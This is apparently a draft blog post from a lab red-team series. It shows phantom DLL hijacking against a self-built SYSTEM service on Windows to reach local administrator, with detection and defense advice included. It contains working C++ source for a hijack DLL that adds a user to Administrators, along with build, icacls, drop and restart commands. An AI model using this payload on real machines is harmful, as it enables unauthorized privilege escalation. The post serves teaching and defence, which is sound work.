---
layout: post
title: "Phantom DLL hijacking in a SYSTEM service"
date: 2026-05-28
description: A service asked for a DLL that existed nowhere on disk. I gave it one.
categories: [windows-security]
tags: [red-team, windows-internals, privilege-escalation, eurosky]
series: eurosky
part: 3
draft: true
---

> All work described in this series was done in an isolated lab, against
> machines I built and own. EuroSky Aviation is a fictional company. Nothing
> here touched a real organization.

A phantom DLL is a dependency a program looks for and never finds, because it
does not exist on the machine at all. The program handles the failure and
carries on. Nobody notices, because nothing breaks.

It is the most convenient kind of DLL hijack. With an ordinary one you are
racing a real file: your copy has to be found earlier in the search order than
the legitimate one. With a phantom, there is no legitimate one. Any file with
the right name in any searched directory wins, because the alternative is
nothing.

The service on this machine ran as `NT AUTHORITY\SYSTEM` and looked for
`inventory_helper_ext.dll` on every start. That file was never installed.

* toc
{:toc}

## Context

Part 2 ended with a captured VPN session and an honest note that the session
never carried me anywhere, because the network it opened did not exist. This
post starts at the next real point in the chain: an unprivileged shell on the
workstation as the user `bob`, reached by assumption rather than by pivot.

What I needed from this step was local administrator. Not SYSTEM — that comes
in part 5, with the kernel driver. Administrator is enough to load a driver,
and loading a driver is the next move.

## Background

### The DLL search order, briefly

When code calls `LoadLibraryA("thing.dll")` with a bare file name, Windows walks
a list of directories and takes the first match: the directory the executable
was loaded from, then `System32`, the 16-bit system directory, the Windows
directory, the current directory, and finally each entry in `PATH`. Part of this
is covered in more detail in my [standalone post on DLL
hijacking](/posts/dll-hijack/).

The directory the executable came from is first. For a service installed in
`C:\Program Files\...`, that is normally fine, because normal users cannot write
to `C:\Program Files`. Normally.

### Why the payload is not in DllMain

The obvious place to put code in a hijacked DLL is `DllMain`, which runs
automatically when the module is mapped. It is also the wrong place.

`DllMain` executes while the loader holds a process-wide lock. Inside that lock,
a large set of operations is unsafe: loading another library, creating a thread
and waiting on it, calling anything that itself needs the loader, most COM, most
network APIs. The documented list of what you may safely do is very short.
Violating it does not reliably crash — it reliably *sometimes* crashes, which is
worse, because it works on your machine and deadlocks on the target.

`NetLocalGroupAddMembers`, the call I needed, lives in `netapi32.dll` and pulls
in further dependencies. Calling it from `DllMain` means calling the loader from
inside the loader.

So the DLL does nothing at `DLL_PROCESS_ATTACH` and returns `TRUE`. The work is
in an exported function the service calls afterwards, outside the lock. This is
the ordinary way to write a hijack DLL, and the reason is mechanical, not
stealth.

## What I did

### Building the vulnerable service

The service is mine. I wrote it, compiled it and installed it, specifically so
there would be something to hijack:

```
x86_64-w64-mingw32-g++ EuroSky_InventorySync.cpp -o EuroSky_InventorySync.exe \
    -static-libgcc -static-libstdc++

sc create EuroSky_InventorySync \
    binPath= "C:\Program Files\EuroSky\bin\EuroSky_InventorySync.exe" \
    start= auto obj= LocalSystem
```

`obj= LocalSystem` is what makes this interesting. Anything the service loads
runs with the machine's highest local authority.

### Finding the phantom with Procmon

I ran Sysinternals Process Monitor and filtered on the service process. The
service probes for its plugin on every start, and the probe fails every time:

```
1:59:15 PM  EuroSky_InventorySync.exe  9452  CreateFile
  C:\Program Files\EuroSky\bin\inventory_helper_ext.dll
  NAME NOT FOUND   Desired Access: Generic Read/Execute
```

`NAME NOT FOUND` is the whole finding. It means the path was searched and
nothing was there. On a real host you look for exactly this pattern: a
privileged process repeatedly asking for a file that is absent, in a directory
you might be able to write to.

<!-- CHECK: the Procmon evidence is a CreateFileW probe, not a LoadLibrary
     call. The report does not say explicitly which call ultimately maps the
     module and invokes StartSync. Worth confirming against the service source
     before publishing. -->

### The permission that made it work

This is the part that needs saying plainly: **the directory was writable
because I made it writable.** While building the lab I ran:

```
icacls "C:\Program Files\EuroSky\bin" /grant bob:(OI)(CI)M
```

That grants `bob` modify rights on the service directory and everything under
it. It is a misconfiguration I introduced on purpose so that the rest of the
chain had somewhere to start.

I want to be clear about what that costs the result. Finding a service with a
phantom dependency is common. Finding one whose directory a standard user can
write to is the rare half, and it is the half I skipped. This post demonstrates
the mechanism, not the prevalence.

### The payload

The DLL exports the function the service asks for and does one thing:

```cpp
void FileSync() {
    LOCALGROUP_MEMBERS_INFO_3 memberInfo = { 0 };
    memberInfo.lgrmi3_domainandname = (LPWSTR)L"bob";

    NET_API_STATUS status = NetLocalGroupAddMembers(
        NULL,               // local machine
        L"Administrators",  // target group
        3,                  // level 3: name-based
        (LPBYTE)&memberInfo,
        1);
}

extern "C" __declspec(dllexport) void StartSync() {
    FileSync();
}
```

Compiled against `netapi32`:

```
x86_64-w64-mingw32-g++ -shared -o inventory_helper_ext.dll \
    inventory_helper_ext.cpp -lnetapi32
```

`NetLocalGroupAddMembers` is a documented, supported Windows API. It is not a
trick. It is the same call the Computer Management console makes when an
administrator adds someone to a group, and that is the only reason it is
attractive: it does not touch the SAM hive directly, and it does not require
reimplementing anything.

### Running it

Drop the DLL into the writable directory, restart the service, check the group:

```
copy inventory_helper_ext.dll "C:\Program Files\EuroSky\bin\"
net stop EuroSky_InventorySync && net start EuroSky_InventorySync
net localgroup Administrators
```

`bob` is in the list.

## Output

```
C:\> net localgroup Administrators
Alias name     Administrators
Comment        Administrators have complete and unrestricted access ...

Members
-------------------------------------------------------------------------------
Administrator
bob
The command completed successfully.
```

## Findings

**The result is local administrator, not SYSTEM.** The DLL runs inside a SYSTEM
process, so for the duration of that call it has SYSTEM authority — but all it
does with that authority is edit a group. `bob`'s next logon token is an
administrator token. Getting an actual SYSTEM context is a separate problem, and
it is what part 5 is for. I am saying this because it would have been easy to
write "escalated to SYSTEM via DLL hijacking" and it would not have been true.

**The restart is the weak link.** `net stop` and `net start` need rights `bob`
did not have before the escalation. I restarted the service by hand. A real
operator would wait for a reboot, or for the service to fail and auto-restart,
or find a trigger that reloads it. My run does not prove that wait is short or
that the trigger exists.

**Using a documented API does not hide the action.** My report claimed this
approach "bypasses detection mechanisms focused on raw SAM registry writes". The
first half is true: nothing writes to SAM directly. The conclusion is backwards.
`NetLocalGroupAddMembers` produces Windows Security event 4732, which is
generated by default on every supported Windows version and is one of the
better-watched events in any SIEM. Direct SAM manipulation would be *stealthier*
here, not less stealthy. I picked the loud option and described it as the quiet
one.

**Nothing was measured.** No EDR was installed. No Sysmon was running during the
attack. I know the technique worked because `bob` ended up in the group; I know
nothing about what it looked like from the defensive side, because there was no
defensive side.

## Detection and defense

**Watch for file creation in service directories.** Sysmon Event ID 11
(FileCreate) scoped to `C:\Program Files\`, `C:\Program Files (x86)\` and any
other service install root, filtered on the writing account, catches the drop
itself. A non-administrative account writing a `.dll` next to a service binary
has no legitimate explanation.

**Watch for module loads that do not belong.** Sysmon Event ID 7 (ImageLoad)
from a service process, filtered to unsigned modules or modules outside the
set that service normally loads. The phantom DLL is unsigned and brand new, so
both the signature and the baseline catch it.

**Alert on Security 4732.** A member added to the local Administrators group,
where the subject is a service process rather than an administrator at a
console, is a strong and simple rule. As noted above, the attack generates this
event by design.

**Audit writable service directories, in advance.** This is the one that would
have prevented the whole post. Enumerating directories in the search path of
every auto-start service and checking whether non-administrative principals hold
write or modify rights is a scan you can run once a quarter. Tools like
`accesschk` do it in a line. If the ACL I granted had been caught by such a
scan, nothing after this point in the chain would have happened.

**Fix the code where you own it.** Absolute paths, or `SetDefaultDllDirectories`
with `LOAD_LIBRARY_SEARCH_SYSTEM32`, remove the search order from the equation.

## MITRE ATT&CK

| Tactic | Technique | ID |
|---|---|---|
| Discovery | System Service Discovery | T1007 |
| Persistence / Privilege Escalation | Hijack Execution Flow: DLL Search Order Hijacking | T1574.001 |
| Privilege Escalation | Abuse Elevation Control Mechanism | T1548 |
| Persistence | Account Manipulation | T1098 |

Next: with local administrator in hand, moving off interactive shells and onto
a C2 channel.
